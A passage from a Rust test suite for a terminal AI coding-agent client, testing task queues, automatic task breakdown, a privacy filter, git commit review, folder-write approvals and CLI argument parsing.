        &store,
        &tx,
        &mut handle
    ));
    assert_eq!(state.input_queue.front().unwrap().id, queued);
    state.plan_proposal = None;
    state.work_state.lock().unwrap().agent_graph.status =
        crate::agent_graph::AgentGraphStatus::Running;
    assert!(!drain_next_queued_input(
        &mut state,
        &CaConfig::default(),
        &store,
        &tx,
        &mut handle
    ));
    assert_eq!(state.input_queue.front().unwrap().id, queued);
}

#[test]
fn automatic_map_terminal_outcomes_release_queue_without_finishing_foreground_work() {
    let mut state = AppState::default();
    apply_automatic_map_outcome(&mut state, crate::agent_graph::AgentGraphStatus::Completed);
    assert!(queue::should_drain_after(state.turn_lifecycle.outcome));
    for status in [
        crate::agent_graph::AgentGraphStatus::Paused,
        crate::agent_graph::AgentGraphStatus::Failed,
        crate::agent_graph::AgentGraphStatus::Cancelled,
    ] {
        apply_automatic_map_outcome(&mut state, status);
        assert!(!queue::should_drain_after(state.turn_lifecycle.outcome));
    }
    state.turn_lifecycle.begin();
    apply_automatic_map_outcome(&mut state, crate::agent_graph::AgentGraphStatus::Completed);
    assert!(state.turn_lifecycle.is_active());
}

#[test]
fn automatic_map_failed_queue_admission_retains_draft_and_returns_false() {
    let root = tempfile::tempdir().unwrap();
    let blocked = root.path().join("not-a-directory");
    std::fs::write(&blocked, "block saves").unwrap();
    let store = session::SessionStore::new(blocked);
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "test".into(),
        id: "chosen".into(),
        display_name: "Chosen".into(),
    });
    state.automatic_task_breakdown = true;
    let first = state.input_queue.enqueue("Plan this queued task").unwrap();
    let second = state.input_queue.enqueue("Keep following work").unwrap();
    state.turn_lifecycle.begin();
    {
        state.baseline_local_turn();
        state.turn_lifecycle.complete();
    }
    let (tx, _rx) = mpsc::unbounded_channel();
    let mut handle = None;
    assert!(!drain_next_queued_input(
        &mut state,
        &CaConfig::default(),
        &store,
        &tx,
        &mut handle
    ));
    assert_eq!(state.input_queue.front().unwrap().id, first);
    assert_eq!(state.input_queue.len(), 2);
    assert_ne!(first, second);
    assert!(state.messages.is_empty());
    assert!(state.current_session.is_none());
    assert!(state.work_state.lock().unwrap().plan_workflow.is_none());
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("Could not save task breakdown"));
    assert!(handle.is_none());
}

#[test]
fn automatic_map_admission_preserves_connected_input_queue_and_review_boundary() {
    let root = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = root.path().to_string_lossy().into_owned();
    state.current_model = Some(ModelInfo {
        provider: "test".into(),
        id: "chosen".into(),
        display_name: "Chosen".into(),
    });
    state.automatic_task_breakdown = true;
    state.pending_attachment_context = Some("CONNECTED-TEXT-CANARY".into());
    let selected = state.input_queue.enqueue("Do the task").unwrap();
    let following = state.input_queue.enqueue("Keep queued").unwrap();
    assert!(begin_automatic_task_map(
        &mut state,
        &store,
        "Do the task",
        "Expanded file content",
        Some(selected)
    ));
    assert!(state.privacy_editor.is_none());
    assert_eq!(state.input_queue.front().unwrap().id, following);
    let work = state.work_state.lock().unwrap();
    assert!(work.automatic_task_map);
    let workflow = work.plan_workflow.as_ref().unwrap();
    assert!(workflow.goal.contains("Expanded file content"));
    assert!(workflow.goal.contains("CONNECTED-TEXT-CANARY"));
    assert!(workflow.implementation.is_none());
    assert!(work.agent_graph.approved_revision.is_none());
    let dispatch = plan_workflow::next_dispatch(&work).unwrap().unwrap();
    assert!(dispatch.prompt.contains(automatic_tasks::GUIDANCE));
    assert!(dispatch.output_schema.unwrap()["properties"]
        .get("graph")
        .is_some());
    assert_eq!(dispatch.route.provider, "test");
    let saved = store
        .load(&state.current_session.as_ref().unwrap().id.to_string())
        .unwrap();
    assert_eq!(saved.work_state, *work);
}

#[test]
fn chatgpt_shim_send_does_not_start_an_automatic_task_map() {
    let root = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = root.path().to_string_lossy().into_owned();
    state.current_model = Some(ModelInfo {
        provider: "chatgpt-shim".into(),
        id: "gpt-5.6-thinking".into(),
        display_name: "thinking".into(),
    });
    state.automatic_task_breakdown = true;
    assert!(!begin_automatic_task_map(
        &mut state,
        &store,
        "I just don't think that's necessary",
        "I just don't think that's necessary",
        None,
    ));
    assert!(state.messages.is_empty());
    let work = state.work_state.lock().unwrap();
    assert!(!work.automatic_task_map);
    assert!(work.plan_workflow.is_none());
}

#[test]
fn filter_breakdown_commits_once_and_preserves_other_queued_work() {
    for (after_commit_error, automatic) in
        [(false, false), (true, false), (false, true), (true, true)]
    {
        let root = tempfile::tempdir().unwrap();
        let store = session::SessionStore::new(root.path().join("sessions"));
        let mut state = AppState::new(context::ShellHistory::in_memory());
        let manager = agent::subagent::AgentManager::new(
            Arc::new(GraphWorkspaceRunner {
                roots: Arc::new(Mutex::new(Vec::new())),
            }),
            agent::subagent::AgentLimits::default(),
        );
        state.agents = Some(manager.clone());
        begin_interactive_parent_task(&mut state);
        let previous_turn = manager.current_parent_turn();
        state.current_model = Some(ModelInfo {
            provider: "test-provider".into(),
            id: "chosen-model".into(),
            display_name: "Chosen".into(),
        });
        let task = "1. Inspect parser\n2. Update docs";
        let selected = state.input_queue.enqueue(task).unwrap();
        let following = state.input_queue.enqueue("Keep this queued").unwrap();
        state.pending_filter_task = Some((task.into(), task.into(), Some(selected)));
        state.work_state.lock().unwrap().automatic_task_map = automatic;
        prepare_filter_breakdown(&mut state, &store, |state, store| {
            let id = save_current_session(state, store)?;
            if after_commit_error {
                Err(std::io::Error::other("injected after commit"))
            } else {
                Ok(id)
            }
        })
        .unwrap();
        assert_eq!(
            state
                .messages
                .iter()
                .filter(|m| m.role == Role::User && m.content == task)
                .count(),
            1
        );
        assert_eq!(state.input_queue.front().unwrap().id, following);
        assert_ne!(manager.current_parent_turn(), previous_turn);
        assert_eq!(
            state.active_agent_turn_id,
            Some(manager.current_parent_turn())
        );
        let work = state.work_state.lock().unwrap();
        let dispatch = plan_workflow::next_dispatch(&work).unwrap().unwrap();
        assert_eq!(dispatch.route.provider, "test-provider");
        assert_eq!(dispatch.route.model, "chosen-model");
        assert!(dispatch.prompt.contains(task));
        assert!(work
            .plan_workflow
            .as_ref()
            .unwrap()
            .implementation
            .is_none());
        let saved = store
            .load(&state.current_session.as_ref().unwrap().id.to_string())
            .unwrap();
        assert_eq!(saved.messages.len(), state.messages.len());
        assert_eq!(saved.queued_inputs.len(), 1);
    }
}

#[test]
fn filter_breakdown_save_failure_restores_held_task_and_queue() {
    let root = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    begin_interactive_parent_task(&mut state);
    let previous_turn = state.active_agent_turn_id;
    state.current_model = Some(ModelInfo {
        provider: "test-provider".into(),
        id: "chosen-model".into(),
        display_name: "Chosen".into(),
    });
    let task = "1. Inspect parser\n2. Update docs";
    let selected = state.input_queue.enqueue(task).unwrap();
    state.input_queue.enqueue("Keep this queued").unwrap();
    state.pending_filter_task = Some((task.into(), task.into(), Some(selected)));
    let count = state.messages.len();
    assert!(
        prepare_filter_breakdown(&mut state, &store, |_, _| Err(std::io::Error::other(
            "injected before commit"
        )))
        .is_err()
    );
    assert_eq!(state.messages.len(), count);
    assert_eq!(state.input_queue.front().unwrap().id, selected);
    assert_eq!(state.input_queue.len(), 2);
    assert!(state.pending_filter_task.is_some());
    assert!(state.work_state.lock().unwrap().plan_workflow.is_none());
    assert!(state.current_session.is_none());
    assert_eq!(state.active_agent_turn_id, previous_turn);
}

#[test]
fn filter_breakdown_does_not_drop_connected_attachment_content() {
    let root = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.pending_attachment_context = Some("CONNECTED_ATTACHMENT_CANARY".into());
    state.pending_filter_task = Some(("task".into(), "task".into(), None));
    assert!(prepare_filter_breakdown(&mut state, &store, |_, _| panic!(
        "must not save incomplete input"
    ))
    .is_err());
    assert_eq!(
        state.pending_attachment_context.as_deref(),
        Some("CONNECTED_ATTACHMENT_CANARY")
    );
    assert!(state.pending_filter_task.is_some());
    assert!(state.work_state.lock().unwrap().plan_workflow.is_none());
}

#[test]
fn filter_breakdown_does_not_skip_requested_skill_loading() {
    let root = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let task = "$required-skill\n1. Inspect parser\n2. Update documentation";
    state.pending_filter_task = Some((task.into(), task.into(), None));
    let error = prepare_filter_breakdown(&mut state, &store, |_, _| {
        panic!("must not save incomplete skill context")
    })
    .unwrap_err();
    assert!(error.contains("requested skills"));
    assert!(state.pending_filter_task.is_some());
    assert!(state.current_session.is_none());
}

#[test]
fn filter_guide_resolved_queue_keeps_origin_for_cancel_and_no_guide_does_not_strand_it() {
    let root = tempfile::tempdir().unwrap();
    let sessions = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let raw = "Review https://example.test/security";
    let origin = queue::PendingInput::new(raw);
    let next = state.input_queue.enqueue("following task").unwrap();
    state.filter_queue_origin = Some(origin.clone());
    assert!(hold_resolved_filter_guide(&mut state, raw, raw));
    assert_eq!(
        state.pending_filter_task.as_ref().unwrap().2,
        Some(origin.id)
    );
    assert_eq!(state.input_queue.front().unwrap(), &origin);
    assert!(state.filter_queue_origin.is_none());
    state
        .privacy_editor
        .as_mut()
        .unwrap()
        .handle(&tui::Event::Key(
            crossterm::event::KeyCode::Esc,
            crossterm::event::KeyModifiers::NONE,
        ));
    assert!(dispatch_filter_guide(&mut state, &sessions).is_none());
    assert_eq!(state.input_queue.front().unwrap().id, next);
    assert_eq!(state.input, raw);
    let saved = sessions
        .load(&state.current_session.as_ref().unwrap().id.to_string())
        .unwrap();
    assert_eq!(saved.queued_inputs.len(), 1);
    assert_eq!(saved.queued_inputs[0].id, next);

    state.filter_queue_origin = Some(queue::PendingInput::new("plain task"));
    assert!(!hold_resolved_filter_guide(
        &mut state,
        "plain task",
        "plain task"
    ));
    assert!(state.filter_queue_origin.is_none());
    assert_eq!(state.input_queue.len(), 1);
    assert!(!hold_for_filter_guide(
        &mut state,
        "plain task",
        "plain task",
        None
    ));
    assert!(state.reviewed_filter_task.is_none());
}

#[test]
fn filter_guide_queue_cancel_save_failure_keeps_exact_task_for_retry() {
    let root = tempfile::tempdir().unwrap();
    let blocked = root.path().join("blocked");
    std::fs::write(&blocked, "not a directory").unwrap();
    let sessions = session::SessionStore::new(blocked);
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let raw = "Review https://example.test/security";
    let first = state.input_queue.enqueue(raw).unwrap();
    let before = state.input_queue.persisted_items();
    assert!(hold_for_filter_guide(&mut state, raw, raw, Some(first)));
    state
        .privacy_editor
        .as_mut()
        .unwrap()
        .handle(&tui::Event::Key(
            crossterm::event::KeyCode::Esc,
            crossterm::event::KeyModifiers::NONE,
        ));
    assert!(dispatch_filter_guide(&mut state, &sessions).is_none());
    assert_eq!(state.input_queue.persisted_items(), before);
    assert!(state.pending_filter_task.is_some());
    assert!(state.privacy_editor.as_ref().unwrap().is_guided());
    assert!(state.messages.is_empty());
    assert!(state.input.is_empty());
}

#[test]
fn filter_guide_plain_tasks_do_not_open_and_changed_content_needs_review() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    assert!(!hold_for_filter_guide(
        &mut state,
        "Fix the tests",
        "Fix the tests",
        None
    ));
    state.reviewed_filter_task = Some("previous contents".into());
    assert!(hold_for_filter_guide(
        &mut state,
        "Inspect @notes.txt",
        "new contents",
        None
    ));
    assert!(state.pending_filter_task.is_some());
}

#[test]
fn privacy_filter_command_opens_editor_and_keeps_legacy_report_available() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[test]
fn filter_command_turns_the_preview_off_and_on_without_arming() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[test]
fn compact_command_queues_validated_focus_and_rejects_controls() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# compact command test\n").unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Compact,
            args: "  focus on café auth  ".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert_eq!(
        state
            .checkpoint_request
            .take()
            .and_then(context::ContextCheckpointRequest::into_focus)
            .as_deref(),
        Some("focus on café auth")
    );

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Compact,
            args: "bad\nfocus".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(state.checkpoint_request.is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Compact focus must be a single line without control characters")
    );

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Compact,
            args: "here".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert_eq!(
        state
            .checkpoint_request
            .take()
            .and_then(|request| request.retained_completed_exchanges()),
        Some(2)
    );

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Compact,
            args: "here 0".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert!(state.checkpoint_request.is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Compact retained exchange count must be between 1 and 32")
    );
}

#[test]
fn commit_results_discard_stale_generations_and_preserve_failure_context() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.change_review =
        changes::ChangeReviewState::open_for(changes::ChangeReviewPurpose::Commit);
    let generation = state.change_review.generation;
    let snapshot = git_commit_test_snapshot();
    assert!(!apply_commit_prepared_result(
        &mut state,
        Ok(snapshot.clone()),
        "stale".into(),
        generation.wrapping_sub(1),
    ));
    assert_eq!(state.change_review.mode, changes::ChangeViewMode::List);
    assert!(apply_commit_prepared_result(
        &mut state,
        Ok(snapshot),
        "Focused subject".into(),
        generation,
    ));
    assert_eq!(state.change_review.mode, changes::ChangeViewMode::Confirm);
    assert!(!state.change_review.commit_selected);

    assert!(apply_commit_finished_result(
        &mut state,
        Err(changes::GitCommitFailure {
            message: "hook rejected the commit".into(),
            uncertain: false,
        }),
        "Focused subject".into(),
        generation,
    ));
    assert_eq!(state.change_review.mode, changes::ChangeViewMode::Subject);
    assert_eq!(state.change_review.subject, "Focused subject");
    assert_eq!(
        state.change_review.error.as_deref(),
        Some("hook rejected the commit")
    );
    assert!(state.changes_load_requested);

    let loaded = changes::ChangeReviewLoad {
        repository: Some(changes::GitRepositoryState {
            root: "/tmp/repo".into(),
            branch: "master".into(),
            head: Some("1".repeat(40)),
        }),
        changes: changes::ChangeSet::default(),
        hunk_keys: std::collections::BTreeMap::new(),
    };
    assert!(apply_changes_loaded_result(
        &mut state,
        Ok(loaded),
        generation,
    ));
    assert_eq!(
        state.change_review.error.as_deref(),
        Some("hook rejected the commit")
    );
    assert_eq!(state.change_review.subject, "Focused subject");
}

#[test]
fn commit_success_uncertainty_and_cancelled_head_drift_are_explicit() {
    let mut success = AppState::new(context::ShellHistory::in_memory());
    success.change_review =
        changes::ChangeReviewState::open_for(changes::ChangeReviewPurpose::Commit);
    let generation = success.change_review.generation;
    assert!(apply_commit_finished_result(
        &mut success,
        Ok(changes::GitCommitResult {
            sha: "a".repeat(40),
            short_sha: "a".repeat(12),
            subject: "Focused subject".into(),
        }),
        "Focused subject".into(),
        generation,
    ));
    assert!(!success.change_review.open);
    assert_eq!(
        success.status_message.as_deref(),
        Some("Committed aaaaaaaaaaaa Focused subject")
    );

    let mut uncertain = AppState::new(context::ShellHistory::in_memory());
    uncertain.change_review =
        changes::ChangeReviewState::open_for(changes::ChangeReviewPurpose::Commit);
    let generation = uncertain.change_review.generation;
    assert!(apply_commit_finished_result(
        &mut uncertain,
        Err(changes::GitCommitFailure {
            message: "HEAD moved; inspect the repository".into(),
            uncertain: true,
        }),
        "Focused subject".into(),
        generation,
    ));
    assert!(!uncertain.change_review.open);
    assert_eq!(
        uncertain.status_message.as_deref(),
        Some("HEAD moved; inspect the repository")
    );

    let mut cancelled = AppState::new(context::ShellHistory::in_memory());
    cancelled.change_review =
        changes::ChangeReviewState::open_for(changes::ChangeReviewPurpose::Commit);
    cancelled.change_review.cancelled_operation = true;
    cancelled.change_review.cancelled_commit_head = Some(Some("1".repeat(40)));
    let generation = cancelled.change_review.generation;
    let loaded = changes::ChangeReviewLoad {
        repository: Some(changes::GitRepositoryState {
            root: "/tmp/repo".into(),
            branch: "master".into(),
            head: Some("3".repeat(40)),
        }),
        changes: changes::ChangeSet::default(),
        hunk_keys: std::collections::BTreeMap::new(),
    };
    assert!(apply_changes_loaded_result(
        &mut cancelled,
        Ok(loaded),
        generation,
    ));
    assert!(cancelled
        .change_review
        .error
        .as_deref()
        .is_some_and(|error| error.contains("uncertain outcome") && error.contains("HEAD")));
}

#[derive(Default)]
struct FakeProviderSecrets {
    values: Mutex<HashMap<String, Vec<u8>>>,
}

impl crate::provider_secrets::ProviderSecretStore for FakeProviderSecrets {
    fn load(&self, provider: &str) -> anyhow::Result<Option<Vec<u8>>> {
        Ok(self.values.lock().unwrap().get(provider).cloned())
    }

    fn store(&self, provider: &str, secret: &[u8]) -> anyhow::Result<()> {
        self.values
            .lock()
            .unwrap()
            .insert(provider.to_string(), secret.to_vec());
        Ok(())
    }

    fn delete(&self, provider: &str) -> anyhow::Result<()> {
        self.values.lock().unwrap().remove(provider);
        Ok(())
    }
}

fn test_skill_registry() -> std::sync::Arc<std::sync::Mutex<skills::SkillRegistry>> {
    std::sync::Arc::new(std::sync::Mutex::new(skills::SkillRegistry::empty()))
}

fn test_work_state() -> std::sync::Arc<std::sync::Mutex<work::WorkState>> {
    std::sync::Arc::new(std::sync::Mutex::new(work::WorkState::default()))
}

fn test_hook_runner() -> hooks::HookRunner {
    hooks::HookRunner::new(Vec::new(), sandbox::SandboxMode::PolicyOnly)
}

async fn bug292_folder_request(
    workspace: &workspace::WorkspaceContext,
    arguments: serde_json::Value,
    mode: ApprovalMode,
    rules: &[crate::permission::PermissionRule],
) -> crate::interaction::ToolBatchOutcome {
    execute_pending_tools_async_with_email(
        &[ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "grant-export".into(),
            name: crate::write_access::TOOL_NAME.into(),
            arguments: arguments.to_string(),
            status: ToolStatus::Running,
            output: None,
            started_at: Some(chrono::Utc::now()),
        }],
        &mode,
        workspace,
        5,
        config::CommandOutputPolicy::Bounded,
        &[],
        rules,
        &[],
        sandbox::SandboxMode::Required,
        jobs::JobOwner::new(None),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        None,
        false,
        &test_hook_runner(),
        None,
        None,
        &[],
    )
    .await
}

#[tokio::test]
async fn bug292_folder_approval_is_once_per_live_session_with_bound_resolution() {
    use crate::interaction::{
        InteractionAnswer, InteractionOutcome, InteractionResolution, PendingManualResolution,
    };
    let home = tempfile::tempdir().unwrap();
    let repo = home.path().join("repo");
    let desktop = home.path().join("Desktop");
    std::fs::create_dir(&repo).unwrap();
    std::fs::create_dir(&desktop).unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(&repo).unwrap();
    let arguments = serde_json::json!({"path":desktop,"reason":"Export the report"});
    let outcome = bug292_folder_request(
        &state.workspace,
        arguments.clone(),
        ApprovalMode::RunEverything,
        &[],
    )
    .await;
    assert!(outcome.results.is_empty());
    assert_eq!(outcome.pending.len(), 1);
    let PendingManualResolution::Interaction(pending) = outcome.pending[0].clone() else {
        panic!("folder confirmation expected");
    };
    state.manual_resolutions.begin(outcome.pending);
    let yes = || {
        InteractionOutcome::Answer(InteractionAnswer {
            selected: vec!["yes".into()],
            text: None,
        })
    };
    assert!(!apply_interaction_resolution(
        &mut state,
        InteractionResolution {
            id: pending.id,
            tool_call_id: Some("wrong-call".into()),
            outcome: yes()
        }
    ));
    assert!(state.manual_resolutions.is_active());
    assert!(!state.workspace.has_session_write(&desktop));
    assert!(apply_interaction_resolution(
        &mut state,
        InteractionResolution {
            id: pending.id,
            tool_call_id: Some(pending.tool_call_id),
            outcome: yes()
        }
    ));
    assert!(state
        .workspace
        .has_session_write(&desktop.canonicalize().unwrap()));
    let again =
        bug292_folder_request(&state.workspace, arguments, ApprovalMode::Allowlist, &[]).await;
    assert!(again.pending.is_empty());
    assert_eq!(again.results.len(), 1);
    let pane = state.new_pane_from();
    assert!(!pane
        .workspace
        .has_session_write(&desktop.canonicalize().unwrap()));
    let loaded = session::SessionV2::new("", repo.to_str().unwrap(), "local", "model", Vec::new());
    apply_session_state(&mut state, loaded, false);
    assert!(!state
        .workspace
        .has_session_write(&desktop.canonicalize().unwrap()));
}

#[cfg(unix)]
#[tokio::test]
async fn bug292_folder_denies_cover_canonical_aliases_and_user_cancellation() {
    let home = tempfile::tempdir().unwrap();
    let repo = home.path().join("repo");
    let desktop = home.path().join("Desktop");
    std::fs::create_dir(&repo).unwrap();
    std::fs::create_dir(&desktop).unwrap();
    let alias = home.path().join("alias");
    std::os::unix::fs::symlink(&desktop, &alias).unwrap();
    let workspace = workspace::WorkspaceContext::discover(&repo).unwrap();
    let rule = crate::permission::PermissionRule {
        decision: crate::permission::PermissionDecision::Deny,
        matcher: crate::permission::PermissionMatcher::Path {
            tool: crate::write_access::TOOL_NAME.into(),
            path_pattern: desktop
                .canonicalize()
                .unwrap()
                .to_string_lossy()
                .into_owned(),
        },
    };
    let outcome = bug292_folder_request(
        &workspace,
        serde_json::json!({"path":alias,"reason":"Export"}),
        ApprovalMode::RunEverything,
        &[rule],
    )
    .await;
    assert!(outcome.pending.is_empty());
    assert!(outcome.results[0].output.contains("denied"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.workspace = workspace;
    let outcome = bug292_folder_request(
        &state.workspace,
        serde_json::json!({"path":desktop,"reason":"Export"}),
        ApprovalMode::AutoReview,
        &[],
    )
    .await;
    let crate::interaction::PendingManualResolution::Interaction(pending) =
        outcome.pending[0].clone()
    else {
        panic!("confirmation expected");
    };
    state.manual_resolutions.begin(outcome.pending);
    assert!(apply_interaction_resolution(
        &mut state,
        crate::interaction::InteractionResolution {
            id: pending.id,
            tool_call_id: Some(pending.tool_call_id),
            outcome: crate::interaction::InteractionOutcome::Cancelled
        }
    ));
    assert!(!state
        .workspace
        .has_session_write(&desktop.canonicalize().unwrap()));
}

#[tokio::test]
async fn bug292_job_timer_refresh_is_throttled_and_does_not_make_provider_work() {
    let temp = tempfile::tempdir().unwrap();
    let manager = jobs::JobManager::new();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let id = manager
        .start_sandboxed_owned(
            "sleep 5",
            temp.path().to_string_lossy(),
            true,
            std::time::Duration::from_secs(10),
            vec![temp.path().to_path_buf()],
            false,
            sandbox::SandboxMode::PolicyOnly,
            state.job_owner,
        )
        .await
        .unwrap();
    state.job_list = manager.list_owned(state.job_owner).await;
    state.job_list[0].elapsed = std::time::Duration::ZERO;
    let now = std::time::Instant::now();
    assert!(refresh_active_job_progress(&mut state, &manager, now).await);
    assert!(state.job_list[0].elapsed > std::time::Duration::ZERO);
    assert!(
        !refresh_active_job_progress(
            &mut state,
            &manager,
            now + std::time::Duration::from_millis(999)
        )
        .await
    );
    assert!(
        refresh_active_job_progress(
            &mut state,
            &manager,
            now + std::time::Duration::from_secs(1)
        )
        .await
    );
    assert!(state.messages.is_empty());
    assert!(state.streaming.is_none());
    manager.kill_owned(id, state.job_owner).await.unwrap();
}

#[test]
fn bug292_errors_show_bounded_provider_reason_and_old_history_recovery() {
    let mut state = crate::turn_recovery::State::default();
    state.record_error(
        "deepseek",
        "deepseek-v4-pro",
        &agent::stream::ProviderError::http_with_excerpt(
            400,
            Some("Missing reasoning_content in previous assistant response".into()),
        ),
    );
    let view = state.view();
    assert!(view.contains("Missing reasoning_content"));
    assert!(view.contains("/new"));
    assert!(view.contains("HTTP 400"));
}

#[test]
fn cli_parser_preserves_prompt_and_attachments_in_either_order() {
    let cli = parse_cli_args(["ca", "@src/main.rs", "review", "this", "@Cargo.toml"])
        .expect("valid CLI arguments");

    assert_eq!(cli.one_shot_prompt.as_deref(), Some("review this"));
    assert_eq!(cli.file_mentions, ["src/main.rs", "Cargo.toml"]);
}

#[test]
fn trace_flag_is_process_only_and_bare_profiles_refuse_it() {
    let cli = parse_cli_args(["ca", "--trace", "-p", "inspect"])
        .expect("normal headless tracing should parse");
    assert!(cli.trace);
    assert!(
        parse_cli_args(["ca", "--profile", "bare", "--trace", "-p", "inspect"])
            .unwrap_err()
            .to_string()
            .contains("no persistent trace storage")
    );

    let LaunchArgs::Serve(service) = parse_launch_args(["ca", "serve", "--stdio", "--trace"])
        .expect("service tracing should parse")
    else {
        panic!("serve must select service mode");
    };
    assert!(service.trace);
    assert!(
        parse_launch_args(["ca", "serve", "--stdio", "--profile", "bare", "--trace",]).is_err()
    );
}

#[test]
fn audit_subcommand_selects_a_named_profile_and_rejects_extra_arguments() {
    let LaunchArgs::Audit(audit) =
        parse_launch_args(["ca", "audit", "--profile", "work"]).expect("audit parses")
    else {
        panic!("audit must select audit mode");
    };
    assert_eq!(
        audit.active_profile,
        runtime::ActiveProfile::Named("work".into())
    );
    assert!(parse_launch_args(["ca", "audit", "unexpected"]).is_err());
}

#[test]
fn diagnostics_subcommands_parse_profiles_bounds_and_json() {
    let LaunchArgs::SupportBundle(bundle) = parse_launch_args([
        "ca",
        "support-bundle",
        "--profile",
        "work",
        "--since",
        "2h",
        "--json",
    ])
    .expect("support bundle parses") else {
        panic!("support-bundle must select support-bundle mode");
    };
    assert_eq!(
        bundle.active_profile,
        runtime::ActiveProfile::Named("work".into())
    );
    assert_eq!(bundle.since.as_deref(), Some("2h"));
    assert!(bundle.json);
    assert!(parse_launch_args(["ca", "support-bundle", "--profile", "bare"]).is_err());

    let LaunchArgs::ConfigExplain(explain) =
        parse_launch_args(["ca", "config", "explain", "agent.sandbox_mode", "--json"])
            .expect("config explain parses")
    else {
        panic!("config explain must select provenance mode");
    };
    assert_eq!(explain.selector.as_deref(), Some("agent.sandbox_mode"));
    assert!(explain.json);
    assert!(parse_launch_args(["ca", "config", "unknown"]).is_err());

    let LaunchArgs::Standard(armed) =
        parse_launch_args(["ca", "--filter", "--profile", "bare"]).expect("--filter parses")
    else {
        panic!("--filter stays on the normal launch");
    };
    assert!(armed.filter);
    assert!(matches!(armed.active_profile, runtime::ActiveProfile::Bare));

    let LaunchArgs::FilterCheck(check) = parse_launch_args([
        "ca",
        "filter",
        "check",
        "--profile",
        "bare",
        "--text",
        "secret",
    ])
    .expect("filter check parses") else {
        panic!("filter check must select filter-check mode");
    };
    assert!(matches!(check.active_profile, runtime::ActiveProfile::Bare));
    assert_eq!(check.text.as_deref(), Some("secret"));
    let LaunchArgs::FilterCheck(file_check) = parse_launch_args([
        "ca",
        "filter",
        "check",
        "--file",
        "page.html",
        "--hide",
        "iPhone",
        "--hide",
        "Acme",
        "--hide-urls",
        "--pages",
        "latin",
    ])
    .expect("filter check file parses") else {
        panic!("filter check must select filter-check mode");
    };
    assert_eq!(
        file_check.file.as_deref(),
        Some(std::path::Path::new("page.html"))
    );
    assert_eq!(
        file_check.hide,
        vec!["iPhone".to_string(), "Acme".to_string()]
    );
    assert!(file_check.hide_urls);
    assert_eq!(file_check.pages.as_deref(), Some("latin"));
    let LaunchArgs::FilterCheck(filename_check) = parse_launch_args([
        "ca",
        "filter",
        "check",
        "--filenames",
        "--workspace",
        "synthetic-project",
        "--text",
        "src/private.rs",
    ])
    .expect("filename preview parses") else {
        panic!("filename preview stays on filter check");
